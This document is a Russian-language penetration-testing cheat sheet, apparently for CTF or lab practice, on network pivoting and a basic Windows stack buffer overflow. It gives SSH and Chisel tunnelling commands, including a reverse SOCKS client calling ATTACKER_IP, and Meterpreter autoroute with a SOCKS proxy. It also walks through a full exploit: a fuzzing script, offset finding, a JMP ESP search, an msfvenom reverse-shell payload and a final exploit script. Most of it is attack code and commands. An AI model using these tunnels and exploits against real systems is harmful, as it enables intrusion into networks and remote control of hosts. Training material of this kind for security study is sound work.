# Medium 06: Пивотинг и базовая бинарная эксплуатация

## Философия
Medium-уровень часто добавляет "второй слой" — сеть за скомпрометированным хостом, или бинарник без современных защит. Оба навыка требуют понимания механики, а не готового скрипта.

---

## 1. Обнаружение внутренней сети через скомпрометированный хост

```bash
ip a                        # второй сетевой интерфейс?
ip route
arp -a                       # видны ли другие хосты
cat /etc/hosts
```
Если найден второй интерфейс с другой подсетью — это твой пивот-хост во внутреннюю сеть.

---

## 2. SSH-туннели (простой пивотинг)

```bash
# Локальный форвардинг: доступ к внутреннему сервису через себя
ssh -L 8080:internal-host:80 user@pivot-host

# Динамический форвардинг (SOCKS-прокси через пивот)
ssh -D 9050 user@pivot-host
proxychains nmap -sT -Pn internal-host
```

---

## 3. Chisel (когда SSH недоступен или нужна reverse-схема)

```bash
# На атакующей машине
./chisel server -p 8000 --reverse

# На скомпрометированном хосте (пивоте)
./chisel client ATTACKER_IP:8000 R:socks

# Настройка proxychains на атакующей машине на использование SOCKS
proxychains nmap -sT -Pn -p- internal-host
proxychains firefox internal-webapp.local
```

---

## 4. Port forwarding через Meterpreter

```
meterpreter > run autoroute -s 10.10.20.0/24
meterpreter > background
msf6 > use auxiliary/server/socks_proxy
msf6 > set SRVPORT 1080
msf6 > run
```
Дальше `proxychains` для сканирования/доступа к внутренней сети через сессию Meterpreter.

---

## 5. Двойной пивотинг (через два хоста подряд)

```bash
# Первый туннель: атакующая машина → хост A
ssh -L 9000:hostB_internal_ip:22 user@hostA

# Второй туннель через первый: атакующая машина → hostB через hostA
ssh -p 9000 user@localhost
```

---

## 6. Базовый Buffer Overflow (без защит: без canary/ASLR/NX)

**Шаг 1 — фаззинг для определения точки краша:**
```python
import socket
buffer = b"A" * 3000
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("IP", PORT))
s.send(buffer)
```

**Шаг 2 — определение точного смещения до EIP:**
```bash
# pattern_create (Metasploit) или cyclic (pwntools)
msf-pattern_create -l 3000
# после краша смотрим значение EIP в отладчике (Immunity Debugger)
msf-pattern_offset -q <значение_EIP>
```

**Шаг 3 — проверка bad characters:**
```python
badchars = b"\x01\x02\x03...\xff"  # исключая \x00
```

**Шаг 4 — поиск JMP ESP в незащищённом модуле:**
```
!mona modules             (в Immunity Debugger — ищем модуль без ASLR/SafeSEH)
!mona find -s "\xff\xe4" -m module_name.dll
```

**Шаг 5 — генерация шеллкода и финальный эксплойт:**
```bash
msfvenom -p windows/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -b "\x00" -f python
```
```python
offset = 2003
ret = b"\xaf\x11\x50\x62"      # адрес JMP ESP (little-endian)
padding = b"\x90" * 16          # NOP sled
shellcode = b"..."                # из msfvenom

payload = b"A" * offset + ret + padding + shellcode

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("IP", PORT))
s.send(payload)
```

---

## 7. Web-based пивотинг (когда нет SSH на пивот-хосте)

```bash
# Через веб-шелл + chisel, если только HTTP доступен наружу
# Загрузить chisel-клиент через веб-шелл, запустить его как reverse-подключение к серверу атакующего
```

---

## Чек-лист medium-уровня: пивотинг и BOF
```
1. ip a / route на скомпрометированном хосте → второй интерфейс?
2. SSH доступен на пивоте? → ssh -D для SOCKS-туннеля
3. SSH недоступен? → chisel client/server
4. Через Metasploit-сессию? → autoroute + socks_proxy
5. Бинарник на нестандартном порту без защит? → фаззинг → offset → JMP ESP → шеллкод
```
